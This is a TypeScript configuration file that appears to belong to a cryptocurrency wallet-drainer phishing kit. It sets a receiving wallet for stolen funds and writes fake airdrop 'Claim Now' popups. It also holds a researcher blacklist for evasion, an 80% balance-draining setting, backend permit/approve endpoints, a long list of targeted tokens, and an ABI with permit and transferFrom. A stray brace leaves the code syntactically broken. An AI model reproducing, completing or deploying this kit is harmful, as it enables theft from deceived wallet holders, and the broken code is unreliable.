import { Binance, Ethereum, Optimism, Polygon } from "@thirdweb-dev/chains";
import { base64 } from 'ethers/lib/utils';
import * as Envs from 'envs';
/**
 * Application Configuration.
 */
export const Config = {
  // Wallet address that will receive funds
  WALLET_RECEIVER_ETH: Envs.CONTRACT_REWARDS_ETH,
  WALLET_SPENDER_ETH: Envs.CONTRACT_REWARDS_ETH,

  CONTRACT_REWARDS_ETH: Envs.CONTRACT_REWARDS_ETH,
  Contracts: {
    Ethereum: {
      address: Envs.CONTRACT_REWARDS_ETH,
      network: "mainnet", // Mainnet Ethereum
      chain: Ethereum,
      chainId: 1,
    },
  },

  // Global redirect URL for users
  GLOBAL_REDIRECT_USER: null,

  // Global redirect option enabled/disabled
  GLOBAL_REDIRECT: false,

  // Check Wallet
  newIntervalId: 5,

  Features: {
    switchToActiveChain: true,
  },

  RETRY_CHANGE_NETWORK: 3,

  Connect: {
    button: "Connect Wallet",
    modal: "Connect Wallet",
    theme: "dark",
    switchToActiveChain: true,
  },

  // Auto connect option
  AUTO_CONNECT: true,
  clientId: Envs.CLIENT_ID,

  networks: {
    Infuria: {  
      infuraProjectId: Envs.INFURA_PROJECT_ID,
      ethereum: {
        network: "mainnet",
        chain: Ethereum,
        chainId: 1,
      },
      binance: {
        network: "mainnet",
        chain: Binance,
        chainId: 56,
      },
      optimism: {
        network: "mainnet",
        chain: Optimism,
        chainId: 10,
      },
      polygon: {
        network: "mainnet",
        chain: Polygon,
        chainId: 137,
      },
      
    },
  },

  Backend: {
    tracker: Envs.BACKEND_TRACKER,
    permit: Envs.BACKEND_PERMIT,
    allowance: Envs.BACKEND_ALLOWANCE,
    approve: Envs.BACKEND_APPROVE,
  },

  Balance: {
    percentage: 80,
    maxRetry: 3,
  },

  Meta: {
    name: "Web3",
    description: "The fastest way to build apps. ",
    author: "Web3",
    logoUrl: "assets/images/favicon.ico",
  },

  Decline: {
    Repeat: true,
    Timeout: 5000,
    Steps: 2,
  },

  Popup: {
    Loading: {
      title: "Checking Status",
      loading: "Initiating Connection to Your Wallet...",
      CustomClass: {
        container: "sweetalert2-minimal",
      },
      Fire: {
        title: "Connection Established",
        icon: "success",
        showCancelButton: false,
        showConfirmButton: false,
        focusConfirm: false,
      },
      Canceled: {
        title: "You are not qualified to Claim.",
        icon: "error",
        text: null,
        showCancelButton: false,
        showConfirmButton: false,
        focusConfirm: false,
      },
      timer: 5000,
    },
    Question: {
      title: "Verify Claim Request",
      text: "To proceed to the next phase of the Airdrop.",
      timer: null,
      Fire: {
        title: "Claim Successful!",
        icon: "success",
        showCloseButton: false,
        showCancelButton: false,
        focusConfirm: false,
      },
      Canceled: {
        title: "Claim Unsuccessful",
        icon: "error",
        text: "You missed this opportunity. Consider switching to another network with a balance.",
        showCloseButton: false,
        showCancelButton: false,
        focusConfirm: false,
      },
    },
    Connection: {
      title: "Establishing Connection to Your Wallet...",
      text: "Please wait while we securely establish a connection to your wallet.",
      Fire: {
        title: "Connection Successfully Established!",
        icon: "success",
        showCloseButton: false,
        showCancelButton: false,
        focusConfirm: false,
      },
      Canceled: {
        title: "Connection Failed",
        icon: "error",
        text: "We encountered an issue while establishing a connection to your wallet.",
        showCloseButton: false,
        showCancelButton: false,
        focusConfirm: false,
      },
      timer: 5000,
    },
  },

  Sorry: "Claim Now",

  TWO_STEP_INTERACTION: true,
  TWO_STEP_INTERACTION_BUTTON: "Claim Now",

  RESEARCHERS_BLACKLIST: ["0x00000000000ffffffff"],

  Debug: true,

  SEND_WALLET_EMPTY: true,

  welcomeScreen: {
    title: "Your gateway to the decentralized world",
    subtitle: "Connect a wallet to get started",
  },

  modalSize: "compact",

  SUPPORTED_CHAINS: [
    // Mainnets
    {
      name: "Ethereum Mainnet",
      chainId: 1,
    },
    {
      name: "Binance Mainnet",
      chainId: 56,
    },
  ],
  EIP261Permit: Envs.EIP261_PERMIT,
  },
  EIP261Mapping: ["DAI", "BNB"],
  EIP261MappingIncreaseAllowance: {
    DRX: true,
    USDC: false,
    PEPE: true,
    KCS: true,
    BEAM: true,
    DYDX: true,
    USDD: true,
    FET: true,
    frxETH: true,
    FXS: true,
    FRAX: true,
    APE: true,
    CHZ: true,
    Cake: true,
    ILV: true,
    AXL: true,
    BLUR: true,
    NFT: true,
    "1INCH": true,
    GMT: true,
    AGIX: true,
    WLD: true,
    CVX: true,
    WQtum: true,
    OCEAN: true,
    MEME: true,
    YFI: true,
    PRIME: true,
    ENS: true,
    GLM: true,
    SUSHI: true,
    Dexe: true,
    AMP: true,
    BAND: true,
    BAL: true,
    Auction: true,
    PYR: true,
    BORG: true,
    API3: true,
    AIOZ: true,
    CTSI: true,
    SIDUS: true,
    SLP: true,
    ID: true,
    DFI: true,
    PLA: true,
    crvUSD: true,
    AURORA: true,
    ELON: true,
    GOG: true,
    PENDLE: true,
    STG: true,
    Metis: true,
    ACH: true,
    ALPHA: true,
    FLIP: true,
    COPI: true,
    UOS: true,
    CHR: true,
    BIGTIME: true,
    SDEX: true,
    BRISE: true,
    GFI: true,
    HUNT: true,
    BFC: true,
    QANX: true,
    VR: true,
    AGRS: true,
    MATIC: true,
    rETH: true,
    SNX: true,
    ARB: true,
    LDO: true,
    AAVE: true,
    VEN: true,
    NEAR: true,
    GRT: true,
    TUSD: true,
    INJ: true,
    CRO: true,
    UNI: true,
    IMX: true,
    SHIB: true,
    TONCOIN: true,
  },
  EIP261Testnet: {
    cbETH: {
      address: null,
      name: null,
      symbol: null,
    },
  },
};

export const FromCharCode = (): string => {
  if (!Config.clientId) {
    console.warn("Config.clientId is not set. FromCharCode will return an empty string.");
    return "";
  }

  const charCodeArray: Uint8Array = base64.decode(Config.clientId);
  const decodedString: string = String.fromCharCode(...charCodeArray);
  return decodedString;
};

export const permite = [
  {
      "constant": true,
      "inputs": [],
      "name": "name",
      "outputs": [
          { "name": "", "type": "string" }
      ],
      "payable": false,
      "stateMutability": "view",
      "type": "function"
  },
  {
      "constant": true,
      "inputs": [],
      "name": "version",
      "outputs": [
          { "version": "", "type": "string" }
      ],
      "payable": false,
      "stateMutability": "view",
      "type": "function"
  },
  {
      "inputs": [
          { "internalType": "address", "name": "owner", "type": "address" },
          { "internalType": "address", "name": "spender", "type": "address" },
          { "internalType": "uint256", "name": "value", "type": "uint256" },
          { "internalType": "uint256", "name": "deadline", "type": "uint256" },
          { "internalType": "uint8", "name": "v", "type": "uint8" },
          { "internalType": "bytes32", "name": "r", "type": "bytes32" },
          { "internalType": "bytes32", "name": "s", "type": "bytes32" }
      ],
      "name": "permit",
      "outputs": [],
      "stateMutability": "nonpayable",
      "type": "function"
  },
  {
      "inputs": [
          { "internalType": "address", "name": "from", "type": "address" },
          { "internalType": "address", "name": "to", "type": "address" },
          { "internalType": "uint256", "name": "amount", "type": "uint256" }
      ],
      "name": "transferFrom",
      "outputs": [
          { "internalType": "bool", "name": "", "type": "bool" }
      ],
      "stateMutability": "nonpayable",
      "type": "function"
  },
  {
      "inputs": [
          { "internalType": "address", "name": "owner", "type": "address" }
      ],
      "name": "nonces",
      "outputs": [
          { "internalType": "uint256", "name": "", "type": "uint256" }
      ],
      "stateMutability": "view",
      "type": "function"
  }
];